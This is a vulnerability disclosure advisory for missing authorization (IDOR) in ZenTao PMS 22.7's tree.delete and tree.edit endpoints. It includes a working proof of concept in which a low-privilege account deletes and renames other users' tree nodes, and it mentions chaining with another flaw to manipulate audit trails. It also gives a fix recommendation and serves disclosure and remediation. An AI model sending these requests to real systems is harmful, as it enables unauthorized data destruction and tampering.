# ZTA-2026-006 — ZenTao PMS Arbitrary Tree Node Deletion and Tampering (tree.delete / tree.edit)

| | |
|---|---|
| **Product** | ZenTao Project Management System (open source) |
| **Vendor** | Easycorp / Qingdao Easysoft |
| **Affected versions** | verified on 22.7 |
| **Component** | `module/tree/control.php` → `delete()`, `edit()` (same pattern in `manageChild()`, `updateOrder()`); `module/tree/model.php` → `remove()` |
| **Class** | Missing Authorization (CWE-862), IDOR (CWE-639) |
| **CVSS 3.1** | `AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:H` = **8.1 High** |
| **CNVD** | CNVD-C-2026-1097079 |

## Summary

`tree.delete` and `tree.edit` perform destructive write operations on the URL-supplied `moduleID` with **no object-level authorization** — they never check whether the caller may access the node’s owning object (product / project / doc library / execution). The model layer (`tree->remove()`) likewise has no ACL backstop and directly marks the node and all its children as deleted.

Crucially, the **default dev-role group carries `tree.delete` / `tree.edit` / `tree.manageChild` / `tree.updateOrder` in the privilege matrix** — meaning every standard employee account in a default deployment can delete or rename any tree node in the entire system: product requirement trees, project task trees, document categories, host groups, chart groups. Module IDs are sequential integers, trivially enumerable.

## Proof of Concept (end-to-end, verified on `easysoft/zentao:22.7`)

```
# SCENE: victim tree nodes belong to SECRET-PRODUCT (id=1, acl=private, created by admin).
#        Attacker (dev role) has zero relationship to the object:
#        no whitelist entry, no team membership, empty product member list.

# CONTROL — attacker's normal access to the victim object is denied:
GET /index.php?m=product&f=browse&productID=1  → redirect to user.deny
GET /index.php?m=doc&f=tablecontents&libID=1   → redirect to user.deny

# ATTACK 1 — delete an admin-created doc category
GET /index.php?m=tree&f=delete&moduleID=260&confirm=yes&t=json
→ {"result":"success","load":true,"closeModal":true}
→ DB: zt_module id=260 deleted=1 (subtree gone)

# ATTACK 2 — rename the product chart root node
POST /index.php?m=tree&f=edit&moduleID=32&type=chart&t=json  name=PWNED
→ {"result":"success","message":"保存成功"}
→ DB: zt_module id=32 name="PWNED"
```

"Can write but cannot read" — the attacker is denied even viewing the victim object, yet destructive writes succeed. This rules out any legitimate-access explanation.

## Impact

Any employee account can destroy the navigational structure of the entire system: delete product story trees, project task trees, document categories (cascading to all children), or tamper with their names — a direct integrity attack. While deletions are soft (recoverable), combining with ZTA-2026-004 (arbitrary undelete) lets an attacker delete and restore objects at will, manipulating the audit trail.

## Fix Recommendation

Resolve the owning object from `$module->root` + `$module->type` and enforce object-level ACL in `tree.delete/edit/manageChild/updateOrder` before any mutation; add a defensive object check in `tree->remove()` / `tree->update()` as well.

## Credit

WhiteSRC — 2026-12-01
